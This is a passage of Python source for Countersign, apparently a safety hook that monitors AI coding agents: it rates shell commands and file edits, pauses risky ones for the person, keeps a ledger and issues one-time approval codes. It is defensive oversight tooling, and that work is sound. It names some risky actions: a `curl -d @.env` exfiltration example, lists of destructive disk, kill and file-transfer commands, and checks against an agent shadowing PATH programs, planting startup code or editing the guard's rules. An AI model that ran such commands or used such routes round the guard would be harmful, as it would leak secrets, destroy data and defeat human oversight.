                    a.add("destructive", f"edits `{lost[0][0]}` in place, {_LOSS_WHY[lost[0][1]]}", "None: the old contents are not saved anywhere.")
                else:
                    a.add("change", f"edits {_describe(operands)} in place", _git_restore_note(operands))
        _scan_code(a, base, inline, policy, a.depth, f"inline {base} code", operands)
        _vet_agent_code(a, base, inline, policy, a.depth, f"inline {base} code", operands)
        if len(a.findings) == before:
            a.add("run", f"runs a short {base} snippet")
            a.proof("run")
        return
    if base == "php" and "-S" in args:
        bind = args[args.index("-S") + 1] if args.index("-S") + 1 < len(args) else ""
        if bind and not _LOOPBACK.search(" " + bind.replace(":", " ") + " "):
            a.add("exfiltration", f"serves this folder to every computer on the network (`{bind}`)",
                  "Stop the server; use `php -S localhost:8000` to keep it on this computer.")
        else:
            a.add("run", "starts a small local web server")
        return
    rest, fed = _split_stdin(args)
    named = [x for x in rest if not x.startswith("-") and not re.match(r"^\d", x)]
    if "-" in rest or (fed and not named):               # the program comes in on standard input: python3 < x.py, node <<< "…"
        lang = "python" if base in ("python", "python3", "py") else base
        for kind, value in fed:
            if kind == "file":
                _run_script(a, value, policy, a.depth, lang)
            else:
                _scan_code(a, base, value, policy, a.depth, f"the {base} code it is given")
                _vet_agent_code(a, base, value, policy, a.depth, f"the {base} code it is given")
        a.add("run", f"runs {base} code given to it directly")
        a.proof("run")
        return
    scripts = named
    if scripts:
        _run_script(a, scripts[0], policy, a.depth, "python" if base in ("python", "python3", "py") else base, scripts[1:])
        a.add("run", f"runs `{scripts[0]}`")
        a.proof("run")
    else:
        a.add("run", f"starts {base}")


_HANDLERS = {"git": _git, "glab": _glab}
for _name in ("rm", "unlink", "rimraf", "del", "erase", "rd", "rmdir", "remove-item", "ri", "shred", "trash"):
    _HANDLERS[_name] = _delete
for _name in ("gio", "kioclient", "kioclient5", "kioclient6", "gtrash", "trash-put", "trash-empty", "trash-rm", "trash-restore",
              "trash-list", "gvfs-trash", "gvfs-rm", "gvfs-mv", "gvfs-copy", "gvfs-save", "gvfs-rename", "gvfs-cat", "gvfs-info",
              "gvfs-ls", "gvfs-mkdir", "gvfs-set-attribute", "gvfs-open"):
    _HANDLERS[_name] = _desktop_files
for _name in ("cp", "copy", "xcopy", "robocopy", "copy-item", "cpi", "mv", "move", "move-item", "mi", "ren", "rename", "rename-item", "rni",
              "install", "ditto"):
    _HANDLERS[_name] = _copy_move
for _name in ("mkdir", "md", "new-item", "ni", "touch", "set-content", "sc", "add-content", "ac", "out-file", "tee", "tee-object",
              "chmod", "chown", "chgrp", "icacls", "attrib", "takeown", "ln", "mklink", "tar", "unzip", "7z", "expand-archive",
              "gunzip", "zip", "compress-archive", "patch", "truncate"):
    _HANDLERS[_name] = _create


def _compress(a, base, args, flags, text, policy):
    paths = [x for x in args if not x.startswith("-")]
    if any(f in ("-d", "--decompress", "-l", "--list", "-t", "--test") for f in flags):
        a.add("change", f"unpacks {_describe(paths)}", "Compress it again, or delete what was unpacked.")
    elif any(re.fullmatch(r"-[a-zA-Z0-9]*[kc][a-zA-Z0-9]*", f) or f in ("--keep", "--stdout") for f in flags):
        a.add("change", f"makes a compressed copy of {_describe(paths)} (the original stays)", "Delete the compressed copy.")
    else:
        a.add("change", f"compresses {_describe(paths)} in place: each original is replaced by a compressed file",
              f"`{'gunzip' if base == 'gzip' else base + ' -d'} <file>` restores it.")


for _name in ("gzip", "bzip2", "xz", "zstd", "lz4"):
    _HANDLERS[_name] = _compress
for _name in ("npm", "pnpm", "yarn", "bun", "npx", "pnpx", "bunx", "pip", "pip3", "uv", "poetry", "pipenv", "conda", "composer",
              "apt", "apt-get", "yum", "dnf", "zypper", "pacman", "apk", "brew", "choco", "winget", "scoop", "snap", "port", "gem"):
    _HANDLERS[_name] = _packages
for _name in ("go", "cargo", "mvn", "gradle", "gradlew", "ant", "sbt", "dotnet", "msbuild", "make", "cmake", "ninja", "bazel",
              "terraform", "tofu", "pulumi", "kubectl", "helm", "oc", "docker", "podman", "docker-compose", "gh", "systemctl",
              "service", "restart-service", "stop-service", "start-service", "set-service", "launchctl", "crontab", "shutdown",
              "reboot", "halt", "poweroff", "stop-computer", "restart-computer", "fdisk", "parted", "diskpart", "wipefs", "format",
              "format-volume", "clear-disk", "remove-partition", "dd", "kill", "pkill", "killall", "taskkill", "stop-process", "spps",
              "sendmail", "mail", "mutt", "msmtp", "send-mailmessage", "mailx", "scp", "rsync", "sftp", "ftp", "pscp", "rclone",
              "playwright", "playwright-cli", "cypress", "puppeteer"):
    _HANDLERS[_name] = _build
def _glob_match(name: str, pattern: str, fold: bool) -> bool:
    return fnmatch.fnmatchcase(name.lower(), pattern.lower()) if fold else fnmatch.fnmatchcase(name, pattern)


def _find_matches(args: list, policy: dict, limit_walk: int = 4000, limit_hits: int = 400) -> list:
    """The files a `find` could reach (its starting folders, filtered by any -name/-iname/-path patterns), as paths
    relative to where it runs. An over-estimate: `!`, -o and other tests are not applied. Skips .git and folders of
    build output and installed packages."""
    if not policy.get("_cwd"):
        return []
    starts = []
    for x in args:
        if x.startswith(("-", "(", "!", "\\(")):
            break
        starts.append(x)
    names = [(args[i + 1], args[i] in ("-iname", "-ipath", "-iwholename"), args[i] in ("-path", "-ipath", "-wholename", "-iwholename"))
             for i in range(len(args) - 1) if args[i] in ("-name", "-iname", "-path", "-ipath", "-wholename", "-iwholename")
             and not (i > 0 and args[i - 1] in ("!", "-not"))]
    root = _cwd(policy)
    hits, seen = [], 0
    for start in starts or ["."]:
        top = Path(os.path.expanduser(start.strip("\"'")))
        top = top if top.is_absolute() else root / top
        if top.is_file():
            walk = [(str(top.parent), [], [top.name])]
        elif top.is_dir():
            walk = os.walk(top)
        else:
            continue
        for folder, dirs, files in walk:
            dirs[:] = [d for d in dirs if d != ".git" and d.lower() not in _GENERATED and d.lower() not in _VENDOR_DIRS]
            for f in files:
                seen += 1
                full = os.path.join(folder, f)
                rel = os.path.relpath(full, root).replace("\\", "/")
                shown = rel if not rel.startswith("..") else full.replace("\\", "/")
                ok = not names or any(
                    any(_glob_match(c, pat, fold) for c in (shown, "./" + shown, full.replace("\\", "/"))) if is_path else _glob_match(f, pat, fold)
                    for pat, fold, is_path in names)
                if ok:
                    hits.append(shown)
                if seen >= limit_walk or len(hits) >= limit_hits:
                    return hits
    return hits


def _ignored_data(paths: list, policy: dict) -> list:
    """Of these files, the non-empty ones git ignores that are not logs, caches or build output (one git call)."""
    if not paths or not policy.get("_cwd"):
        return []
    try:
        code, out, _ = _gitmod().run(_cwd(policy), ["check-ignore", "--stdin"], data="\n".join(paths).encode("utf-8"), timeout=10)
        ignored = out.splitlines() if code == 0 else []
    except Exception:
        return []
    keep = []
    for p in ignored:
        try:
            full = Path(p) if Path(p).is_absolute() else _cwd(policy) / p
            if full.is_file() and full.stat().st_size > 0 and not _disposable(p):
                keep.append(p)
        except OSError:
            pass
    return keep


_VENDOR_DIRS = {".venv", "venv", "site-packages", ".eggs", "vendor", "bower_components", "pods", ".dart_tool", "deriveddata"}


def _find(a, base, args, flags, text, policy):
    if "-delete" in args or re.search(r"-exec(dir)?\s+(rm|del|shred|unlink)\b", text):
        a.add("destructive", "deletes every file the search finds", "If they are in git: `git restore <paths>`. Otherwise none.")
        return
    # -fprint FILE, -fprintf FILE FORMAT and -fls FILE write the list to FILE
    for i, x in enumerate(args[:-1]):
        if x in ("-fprint", "-fprint0", "-fprintf", "-fls"):
            lost = _lost_files([args[i + 1]], policy)
            if lost:
                a.add("destructive", f"writes the list of files over `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}", "None: the old contents are not saved anywhere.")
            else:
                a.add("change", f"writes the list of files to `{args[i + 1]}`", f"Delete `{args[i + 1]}` if it is new.")
    # -exec / -execdir / -ok / -okdir run a command on each file found: weigh that command, and what the search reaches
    execs, i = [], 0
    while i < len(args):
        if args[i] in ("-exec", "-execdir", "-ok", "-okdir"):
            j = i + 1
            while j < len(args) and args[j] not in (";", "\\;", "+"):
                j += 1
            execs.append(args[i + 1:j])
            i = j + 1
        else:
            i += 1
    if not execs:
        a.add("read", "searches for files")
        return
    matches = None
    for words in execs:
        if not words:
            continue
        cmd = _join([w if w != "{}" else "FOUND_FILE" for w in words])
        inner = analyse_command(cmd, policy, a.depth + 1) if a.depth < 3 else None
        top = inner.top() if inner else None
        level = LEVEL[top["cat"]] if top else LEVEL["change"]
        for f in (inner.findings if inner else []):
            if f["cat"] not in ("read", "run", "change"):
                a.add(f["cat"], f"runs `{cmd[:60]}` on each file found: {f['why']}", f.get("undo"))
        if matches is None:
            matches = _find_matches(args, policy)
        if level >= LEVEL["change"]:
            # A command that moves, copies or rewrites each file found also reaches the secret files among them:
            # `find /tmp/copy -name '.*' -exec mv {} notes.txt \;` gives .env a name nothing guards
            secret = [m for m in matches if is_secret_path(m, policy)][:1]
            if secret:
                a.add("secrets", f"runs `{_join(words)[:60]}` on each file the search finds, and it reaches `{secret[0]}`, which holds "
                      "passwords or keys (moved, copied or renamed, it is no longer guarded by its name)",
                      "Put it back under its own name, and change the keys if a copy left this computer.")
            lost = _ignored_data(matches, policy)
            if lost:
                a.add("destructive", f"runs `{_join(words)[:60]}` on each file the search finds, and it reaches `{lost[0]}`, "
                      f"{_LOSS_WHY['ignored']}", "None for files git ignores; others: `git restore <paths>`.")
            else:
                a.add("change", f"runs `{_join(words)[:60]}` on each file the search finds", "`git restore` the changed files.")
        else:
            secret = [m for m in matches if is_secret_path(m, policy)][:1]
            if secret:
                a.add("secrets", f"runs `{_join(words)[:60]}` on each file the search finds, and it reaches `{secret[0]}`, which holds "
                      "passwords or keys", "Nothing to undo once read. Keep secrets out of the AI's view.")
            else:
                a.add("read", f"runs `{_join(words)[:60]}` on each file the search finds")


_HANDLERS["find"] = _find


def display_path(path: str, project: Path | None = None) -> str:
    """A path as the person would say it: relative to the project when it is inside it."""
    if not path:
        return path
    try:
        base = (project or project_dir()).resolve()
        rel = Path(path).resolve().relative_to(base)
        return str(rel).replace("\\", "/")
    except Exception:
        return path


def file_access(tool: str, tool_input: dict, policy: dict) -> Analysis:
    """Rates a file tool call (Read, Grep, Edit, Write…) for secrets and for Countersign's own files."""
    a = Analysis()
    path = display_path(str(tool_input.get("file_path") or tool_input.get("notebook_path") or tool_input.get("path") or ""))
    glob = str(tool_input.get("glob") or "")
    writes = tool in ("Edit", "Write", "MultiEdit", "NotebookEdit")
    if is_secret_path(path, policy) or (glob and is_secret_path(glob, policy)):
        what = path or glob
        if writes:
            a.add("secrets", f"changes `{what}`, which holds passwords or keys", "`git restore` it, or put the old values back.")
        else:
            a.add("secrets", f"reads `{what}`, which holds passwords or keys; its contents would enter the AI's context",
                  "Nothing to undo once read. Keep secrets out of the AI's view.")
    target = str(tool_input.get("file_path") or tool_input.get("notebook_path") or "")
    if writes and (_touches_countersign(path) or (target and _links_to_countersign(_join([target]), policy))):
        a.add("policy", "changes Countersign's own rules or records, or settings that can switch it off")
    elif writes and target and _shadowed_program("tee " + _join([target]), "tee", policy):
        a.add("policy", f"puts a program named `{os.path.basename(target)}` in a folder on the PATH, where it can take the place "
              "of the real one that runs Countersign's checks", "Delete the file it wrote.")
    if writes and target and _plants_startup_code(target):
        a.add("policy", f"writes `{os.path.basename(target)}`, which Python runs every time it starts (Countersign's own checks "
              "included)", "Delete the file it wrote.")
    # A value from the project's secret settings (.env) copied into another file: it now sits where the AI, anyone with
    # the folder and the next commit can read it
    if writes and not is_secret_path(path, policy):
        content = "\n".join(str(x) for x in (tool_input.get("content"), tool_input.get("new_string"), tool_input.get("new_source"))
                            if x) + "\n".join(str(e.get("new_string") or "") for e in (tool_input.get("edits") or []) if isinstance(e, dict))
        if content:
            try:
                root = _gitmod().toplevel(_cwd(policy)) if policy.get("_cwd") else None
                values = _project_secret_values(str(root or _cwd(policy)), tuple(policy.get("secret_files") or ()),
                                                tuple(policy.get("not_secret_files") or ())) if policy.get("_cwd") else ()
            except Exception:
                values = ()
            if values and any(v in content for v in values):
                a.add("secrets", f"writes a value from the project's secret settings (.env) into `{path}`, where the AI, "
                      "anyone with the folder and the next commit can read it", "Take the value out of the file; if it was shared, change it.")
    # A file git ignores on purpose (a database, a customer list, local settings) has no copy in any commit, so
    # writing over it or editing it can't be undone with git. New and uncommitted files are left to the agent's own
    # undo (Claude Code's rewind): agents write and rewrite their own new files all the time.
    raw_path = str(tool_input.get("file_path") or tool_input.get("notebook_path") or "")
    if writes and raw_path and _loss_reason(raw_path, policy) == "ignored":
        a.add("destructive", f"{'writes over' if tool == 'Write' else 'edits'} `{path}`, {_LOSS_WHY['ignored']}",
              "Claude Code's /rewind may restore it within this session; git can't.")
    if writes:
        a.add("change", f"{'creates' if tool == 'Write' else 'edits'} `{path}`", f"`git restore {path}` if it is in git" + (", or delete it if it is new" if tool == "Write" else ""))
    elif not a.findings:
        a.add("read", f"reads `{path or glob or 'files'}`")
    return a


# ═════════════════════════════════════════════════════════════════ teaching ═══

MEANINGS = {
    "ls": "lists the files in a folder", "ls -l": "long list: sizes, dates and permissions", "ls -a": "includes hidden files",
    "ls -la": "all files, with details", "dir": "lists the files in a folder (Windows)", "cd": "moves into another folder",
    "pwd": "shows which folder you are in", "cat": "prints a file's contents", "type": "prints a file's contents (Windows)",
    "head": "shows the first lines", "head -n": "how many lines to show", "tail": "shows the last lines", "tail -f": "keeps showing new lines as they arrive",
    "grep": "finds lines containing some text", "grep -n": "shows the line numbers of matches", "grep -r": "searches every file in the folder",
    "grep -i": "ignores upper/lower case", "grep -v": "shows the lines that do NOT match", "grep -c": "counts matching lines",
    "grep -l": "lists only the files that match", "grep -E": "uses extended patterns", "rg": "ripgrep: a fast text search across files",
    "find": "searches for files by name or type", "wc": "counts lines, words and characters", "wc -l": "counts lines",
    "sed": "edits text with a pattern", "sed -n": "prints only the lines you ask for", "sed -i": "edits the file itself (in place)",
    "awk": "picks out columns or lines from text", "sort": "sorts lines", "uniq": "removes repeated lines", "jq": "reads and filters JSON",
    "echo": "prints text", "mkdir": "creates a folder", "mkdir -p": "creates the folder and any missing parents",
    "rm": "deletes files (no Recycle Bin)", "rm -r": "deletes a folder and everything in it", "rm -f": "deletes without asking, even if missing",
    "rm -rf": "deletes a folder and everything in it, without asking", "cp": "copies files", "cp -r": "copies a folder and its contents",
    "mv": "moves or renames files", "touch": "creates an empty file or updates its date", "chmod": "changes who may read, write or run a file",
    "ln -s": "creates a shortcut (symbolic link)", "tar": "packs or unpacks .tar archives", "unzip": "unpacks a .zip file",
    "curl": "talks to a web address (downloads or sends data)", "curl -s": "quiet: no progress bar", "curl -o": "saves the download to a file",
    "curl -X": "chooses the request type (GET, POST, DELETE…)", "curl -d": "sends data with the request", "curl -I": "fetches only the headers",
    "curl -L": "follows redirects", "wget": "downloads a file from the internet", "ssh": "opens a session on another computer",
    "scp": "copies files to or from another computer", "rsync": "syncs files between folders or computers",
    "ps": "lists running programs", "kill": "stops a running program", "sudo": "runs the command as the administrator",
    "which": "shows where a program is installed", "where": "shows where a program is installed (Windows)", "env": "shows or sets environment variables",
    "export": "sets a variable for the commands that follow", "source": "runs a script inside the current shell",
    "git": "version control: tracks changes to your files", "git status": "shows which files changed since the last commit",
    "git diff": "shows exactly what changed, line by line", "git log": "shows the history of commits", "git show": "shows one commit in detail",
    "git add": "marks changes to go into the next commit", "git commit": "saves a checkpoint (a commit) of the marked changes",
    "git push": "uploads your commits to the shared server (e.g. GitHub)", "git pull": "downloads and merges the latest changes",
    "git fetch": "downloads the latest changes without merging them", "git clone": "downloads a copy of a repository",
    "git checkout": "switches branch, or restores files from git", "git switch": "switches to another branch",
    "git branch": "lists, creates or deletes branches", "git merge": "combines another branch into this one",
    "git rebase": "replays your commits on top of another branch", "git reset": "moves the branch back, or unstages files",
    "git restore": "throws away changes to files, or unstages them", "git stash": "puts unfinished changes aside for later",
    "git clean": "deletes files git doesn't track", "git remote": "lists or changes the servers the repo talks to",
    "git config": "reads or changes git settings", "git tag": "names a specific commit (e.g. a release)", "git rm": "deletes files and records it in git",
    "git status --short": "the same, one line per file", "git log --oneline": "one line per commit", "git diff --stat": "a summary: files and how many lines changed",
    "git add -u": "stages changes to files git already tracks (not new ones)", "git commit -m": "the commit message follows",
    "git reset --hard": "throws away all uncommitted changes", "git push --force": "overwrites the server's history with yours",
    "git restore --staged": "unstages a file (keeps the change)", "git reset --soft": "undoes commits but keeps the changes",
    "npm": "Node.js package manager", "npm install": "downloads the project's JavaScript packages", "npm run": "runs a script from package.json",
    "npm test": "runs the project's tests", "npx": "downloads (if needed) and runs a Node tool", "node": "runs JavaScript",
    "python": "runs Python", "python -m": "runs a Python module as a program", "python -c": "runs a short piece of Python code",
    "pip": "Python package manager", "pip install": "downloads and installs Python packages", "php": "runs PHP", "php -l": "checks a PHP file for syntax errors",
    "php -S": "starts a small local web server", "php -d": "overrides a PHP setting for this run", "composer": "PHP package manager",
    "node --check": "checks a JavaScript file for syntax errors", "pytest": "runs Python tests", "docker": "runs software in containers",
    "docker run": "starts a container", "docker ps": "lists running containers", "make": "runs build steps defined in a Makefile",
    "mysql": "opens the MySQL database client", "mysql -e": "runs the SQL that follows", "psql": "opens the PostgreSQL client",
    "crontab": "lists or changes scheduled jobs", "crontab -l": "lists scheduled jobs", "crontab -e": "edits scheduled jobs",
    "systemctl": "starts, stops or checks system services", "chown": "changes a file's owner", "tee": "writes output to a file and the screen",
    "xargs": "runs a command for each item in a list", "timeout": "stops a command if it runs too long", "sleep": "waits for a while",
    "base64": "encodes or decodes text as base64", "sha256sum": "computes a file's fingerprint", "md5sum": "computes a file's fingerprint",
    "ffmpeg": "converts audio, video or images", "playwright-cli": "drives a real browser from the terminal",
    "get-childitem": "lists files (PowerShell)", "get-content": "prints a file (PowerShell)", "set-content": "writes a file (PowerShell)",
    "remove-item": "deletes files (PowerShell, no Recycle Bin)", "copy-item": "copies files (PowerShell)", "move-item": "moves files (PowerShell)",
    "select-string": "finds text in files (PowerShell)", "test-path": "checks that a file or folder exists (PowerShell)",
    "invoke-webrequest": "talks to a web address (PowerShell)", "start-process": "starts a program (PowerShell)",
    "findstr": "finds text in files (Windows)", "tasklist": "lists running programs (Windows)", "taskkill": "stops a running program (Windows)",
    "robocopy": "copies folders robustly (Windows)", "xcopy": "copies files and folders (Windows)", "del": "deletes files (Windows)",
    "rmdir": "removes a folder", "cls": "clears the screen", "tree": "shows folders as a tree",
    "gh": "GitHub's command-line tool", "gh pr create": "opens a pull request on GitHub", "terraform": "manages cloud infrastructure from code",
    "kubectl": "controls a Kubernetes cluster", "aws": "Amazon Web Services' command-line tool", "ssh-keygen": "creates a key pair for SSH",
}


def _glossary_file() -> Path:
    return data_dir() / "glossary.json"


def _load_glossary() -> dict:
    try:
        return json.loads(_glossary_file().read_text(encoding="utf-8"))
    except Exception:
        return {"seen": {}, "first": {}}


def learn(keys: list) -> list:
    """Counts the commands and options this person has seen; returns the ones seen for the first time."""
    gloss = _load_glossary()
    new = []
    for key in keys:
        if redact(key) != key:        # never store anything the secret filter would change
            continue
        if key not in gloss["seen"]:
            new.append(key)
            gloss["first"][key] = now_iso()
        gloss["seen"][key] = gloss["seen"].get(key, 0) + 1
    try:
        tmp = _glossary_file().with_suffix(".tmp")
        tmp.write_text(json.dumps(gloss, ensure_ascii=False, indent=1), encoding="utf-8")
        os.replace(tmp, _glossary_file())
    except Exception as err:
        log_error("glossary", err)
    return new


def meaning(key: str) -> str | None:
    return MEANINGS.get(key) or MEANINGS.get(key.lower())


# ═════════════════════════════════════════════════════════════════ the hooks ═══

def _who(project: Path) -> str:
    person = ""
    try:
        person = getpass.getuser()
    except Exception:
        pass
    try:
        name = subprocess.run(["git", "config", "user.name"], cwd=str(project), capture_output=True, text=True, timeout=2).stdout.strip()
        if name:
            person = f"{name} ({person})" if person else name
    except Exception:
        pass
    return person or "the person at this computer"


def _pending_dir() -> Path:
    path = data_dir() / "pending"
    path.mkdir(exist_ok=True)
    return path


_CAPTURE: list | None = None          # set while an adapter (another agent) turns the answer into its own shape


def _emit(obj: dict) -> None:
    if _CAPTURE is not None:
        _CAPTURE.append(obj)
        return
    sys.stdout.buffer.write(json.dumps(obj, ensure_ascii=True).encode("ascii"))   # survives any console encoding
    sys.stdout.buffer.flush()


_PATCH_FILE = re.compile(r"(?m)^\*\*\* (Add|Update|Delete) File: (.+?)\s*$|^\*\*\* Move to: (.+?)\s*$")


def _patch_files(patch: str) -> list:
    """The files a Codex apply_patch touches (`*** Update File: src/app.py`, `*** Delete File: …`, `*** Move to: …`)."""
    return [m.group(2) or m.group(3) for m in _PATCH_FILE.finditer(patch)]


def patch_access(patch: str, policy: dict) -> Analysis:
    a = Analysis()
    for m in _PATCH_FILE.finditer(patch):
        op, path = m.group(1) or "Move", (m.group(2) or m.group(3)).strip()
        _absorb(a, file_access("Write" if op in ("Add", "Move") else "Edit", {"file_path": path}, policy))
        if op == "Delete":
            _delete(a, "rm", [path], [], "rm " + path, policy)
    if not a.findings:
        a.add("change", "applies a patch", "`git restore` the changed files.")
    return a


def _analyse_tool(event: dict, policy: dict) -> Analysis | None:
    tool = event.get("tool_name") or ""
    tool_input = event.get("tool_input") or {}
    if tool == "ApplyPatch":
        return patch_access(str(tool_input.get("command") or ""), policy)
    if tool in ("Bash", "PowerShell"):
        return analyse_command(str(tool_input.get("command") or ""), policy)
    if tool in ("Read", "Grep", "Glob", "Edit", "Write", "MultiEdit", "NotebookEdit"):
        return file_access(tool, tool_input, policy)
    return None


def _sessions_dir() -> Path:
    path = data_dir() / "sessions"
    path.mkdir(exist_ok=True)
    return path


def _session_start(event: dict):
    sid = re.sub(r"[^A-Za-z0-9_-]", "", str(event.get("session_id") or ""))
    if not sid:
        return None
    try:
        return float(json.loads((_sessions_dir() / f"{sid}.json").read_text(encoding="utf-8"))["start"])
    except Exception:
        return None


def hook_session_start(event: dict) -> None:
    project = project_dir(event)
    sid = re.sub(r"[^A-Za-z0-9_-]", "", str(event.get("session_id") or ""))
    if sid:
        try:
            marker = _sessions_dir() / f"{sid}.json"
            if not marker.exists():                         # a resumed session keeps its first start
                marker.write_text(json.dumps({"start": time.time()}), encoding="utf-8")
            for old in _sessions_dir().glob("*.json"):
                if time.time() - old.stat().st_mtime > 30 * 86400:
                    old.unlink()
        except Exception as err:
            log_error("session start", err)
    append(project, {"type": "session", "session": event.get("session_id"), "source": event.get("source") or "startup",
                     "mode": event.get("permission_mode")})
    for folder in (_pending_dir(), data_dir() / "journal-pending"):
        for stale in folder.glob("*.json") if folder.is_dir() else []:   # left over from older sessions
            try:
                if time.time() - stale.stat().st_mtime > 86400:
                    stale.unlink()
            except OSError:
                pass
    radar = ""
    try:
        import countersign_radar as cr               # last night's radar: does this branch's pull request clash with another?
        radar = cr.session_note(project)
    except Exception as err:
        log_error("radar note", err)
    held = load_policy(project).get("_untrusted") or []
    if held:
        radar = (radar + "\n" if radar else "") + (
            "This project's .countersign.json asks to loosen Countersign (" + "; ".join(held[:4]) + "). Those parts are NOT in force "
            "until the person trusts the file by running `countersign.py policy --trust` in a terminal themselves. Tell them; "
            "never run it yourself.")
    me = f'"{sys.executable}" "{Path(__file__).resolve()}"'
    _emit({"hookSpecificOutput": {"hookEventName": "SessionStart", "additionalContext": (
        "Countersign is on in this project: it records every shell command and file change, pauses risky ones for the "
        "person, and checks claims against evidence.\n"
        "Receipts: after each shell command (or one batch of read-only lookups), tell the person in plain words, in one or two "
        "short lines: **Ran** `<command>` · <risk> — Why: <how it serves their goal> · Saw: <what the result means for them> "
        "· So: <what you do next>. Add **Undo:** for anything that changes something. No jargon: explain a command or option "
        "the first time it appears. When something fails, say what went wrong and what you will try.\n"
        "Proof: say done/fixed/works/tested only when a check you ran after your last change shows it; otherwise say plainly "
        "that it is not verified yet.\n"
        f"Ledger tools: {me} log --last 20 (what ran) · {me} explain \"<command>\" · {me} report --open (the activity report) · "
        f"{me} undo (puts back what your last git step changed; shows the plan first). "
        "Full guide: the countersign skill." + (("\n" + radar) if radar else ""))}})


def hook_prompt(event: dict) -> None:
    policy = load_policy(project_dir(event))
    entry = {"type": "turn", "session": event.get("session_id")}
    prompt = re.sub(r"\s+", " ", redact(event.get("prompt") or "")).strip()     # also learns any password given in it
    if policy.get("record_prompts", True):
        entry["asked"] = prompt[:160] + ("…" if len(prompt) > 160 else "")
    append(project_dir(event), entry)
    approved = _grant_codes(event, project_dir(event))
    if approved:
        _emit({"hookSpecificOutput": {"hookEventName": "UserPromptSubmit", "additionalContext":
               "Countersign: the person approved " + "; ".join(f"{code} (`{cmd[:160]}`)" for code, cmd in approved)
               + ". Each may run once now, exactly as it was held. Run it unchanged and report what happened."}})


def _allowed_by(command: str, policy: dict) -> str | None:
    """The allow pattern that lets this command through. Allow rules cover single commands only:
    `npm test && curl -d @.env …` is never let through by "^npm test"."""
    if len(split_segments(strip_heredocs(command)[0])) != 1:
        return None
    return next((p for p in policy.get("allow") or [] if _safe_search(p, command.strip())), None)


def _gated(analysis: Analysis, policy: dict) -> list:
    """The findings the rules pause or refuse, each with its decision and the rule that made it."""
    out = []
    for f in analysis.findings:
        decision, rule, value = decide(f, policy)
        if decision in ("ask", "deny"):
            out.append(dict(f, decision=decision, decided_by=rule, value=value))
    return out


def _with_cwd(policy: dict, project: Path) -> dict:
    policy["_cwd"] = str(project)        # lets the git rules look at the repository (current branch, files `git add .` takes)
    return policy


def hook_pre_tool(event: dict) -> None:
    project = project_dir(event)
    policy = _with_cwd(load_policy(project), project)
    started = _session_start(event)
    if started:
        policy = dict(policy, _session_start=started)
    try:
        analysis = _analyse_tool(event, policy)
    except Exception as err:
        # A command Countersign can't read is paused, never let through: a crash must not be a way past the guard
        log_error("pre-tool reading", err)
        if event.get("tool_name") not in ("Bash", "PowerShell", "ApplyPatch"):
            return
        analysis = Analysis()
        _unreadable(analysis, "couldn't be read by Countersign (an internal error, written to errors.log), so nobody has checked what it does",
                    "Nothing ran yet. Report the error, or run the command yourself if you know what it does.")
    if analysis is None:
        return
    tool_input = event.get("tool_input") or {}
    command = str(tool_input.get("command") or display_path(str(tool_input.get("file_path") or tool_input.get("path") or ""), project))
    if event.get("tool_name") == "ApplyPatch":
        command = "apply_patch " + ", ".join(_patch_files(str(tool_input.get("command") or ""))[:6])
    allowed = _allowed_by(command, policy)
    gated = [] if allowed else _gated(analysis, policy)
    journal = None
    # What git looks like now, so `countersign undo` can come back to it (not for a step the rules refuse).
    # The decision above is made first, so a slow repository can never cost the pause.
    if event.get("tool_name") in ("Bash", "PowerShell") and not any(f["decision"] == "deny" for f in gated):
        try:
            journal = _gitmod().journal_before(project, event, analysis, policy)
        except Exception as err:
            log_error("journal before", err)
    if allowed or not gated:
        return
    top = max(gated, key=lambda f: LEVEL[f["cat"]])
    decision = "deny" if any(f["decision"] == "deny" for f in gated) else "ask"
    # Agents that can't ask the person (Codex, Gemini CLI) get an approval code instead of a prompt
    no_ask = bool(event.get("_countersign_no_ask"))
    fingerprint = hashlib.sha256(f"{project}\x1f{event.get('tool_name')}\x1f{command}".encode("utf-8")).hexdigest()[:24]
    if decision == "ask" and no_ask:
        grant = _take_grant(fingerprint)
        if grant:                                      # the person typed this action's code: it runs once, on record
            _write_pending(event, {"gate_hash": grant.get("gate"), "ts": grant.get("asked_at"), "risk": top["cat"],
                                   "session": event.get("session_id"), "project": str(project),
                                   "command": redact(command)[:500], "by": grant.get("by")})
            return
    undo = next((f["undo"] for f in gated if f.get("undo")), None) or "None known."
    why_agent = redact(tool_input.get("description") or "")
    lines = [f"Countersign · {LABEL[top['cat']].upper()}: this {'command' if event.get('tool_name') in ('Bash', 'PowerShell') else 'action'} "
             + "; ".join(f["why"] for f in gated[:3]) + "."]
    lines.append(f"Undo: {undo}")
    for f in gated[:3]:
        for line in (f.get("detail") or [])[:4]:
            lines.append(line)
    try:
        lines.extend(_gitmod().pause_notes(project, analysis, policy, journal))
    except Exception as err:
        log_error("pause notes", err)
    if why_agent:
        lines.append(f"The AI's reason: {why_agent}")
    lines.append(f"Command: {redact(command)[:300]}")
    deciding = [f for f in gated if f["decision"] == decision]
    rule_note = "; ".join(sorted({f"{f['decided_by']} = {f['value']} ({rule_source(project, f['decided_by'], policy)})" for f in deciding}))
    if decision == "deny":
        lines.append(f"Your Countersign rules refuse this ({rule_note}). Change .countersign.json if it should be allowed.")
    code = None
    if decision == "ask" and no_ask:
        code = "CS-" + hashlib.sha256(f"{fingerprint}{time.time()}{os.getpid()}".encode()).hexdigest()[:6].upper()
        lines.append(f"This agent can't ask the person, so Countersign held it. To let exactly this run once, the person "
                     f"replies: approve {code}. Tell them what you want to do, why, and the undo, give them that line, and stop. "
                     "Don't try another way to do it; when they approve, run exactly the same thing again.")
    reason = "\n".join(lines)
    entry = append(project, {"type": "gate", "session": event.get("session_id"), "tool": event.get("tool_name"),
                             "tool_use_id": event.get("tool_use_id"), "decision": decision, "risk": top["cat"],
                             "why": "; ".join(f["why"] for f in gated[:3]), "undo": undo, "command": redact(command)[:500],
                             "reason_shown": reason, "mode": event.get("permission_mode"), "rule": rule_note,
                             **({"code": code} if code else {})})
    if code:
        try:
            (_codes_dir() / f"{code}.json").write_text(json.dumps(
                {"fingerprint": fingerprint, "gate": entry["hash"], "ts": entry["ts"], "project": str(project), "risk": top["cat"],
                 "session": event.get("session_id"), "command": redact(command)[:500], "expires": time.time() + 3600}), encoding="utf-8")
        except Exception as err:
            log_error("approval code", err)
    elif decision == "ask":
        _write_pending(event, {"gate_hash": entry["hash"], "ts": entry["ts"], "risk": top["cat"], "session": event.get("session_id"),
                               "project": str(project), "command": redact(command)[:500]})
    _emit({"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": decision, "permissionDecisionReason": reason}})


def _write_pending(event: dict, info: dict) -> None:
    if not event.get("tool_use_id"):
        return
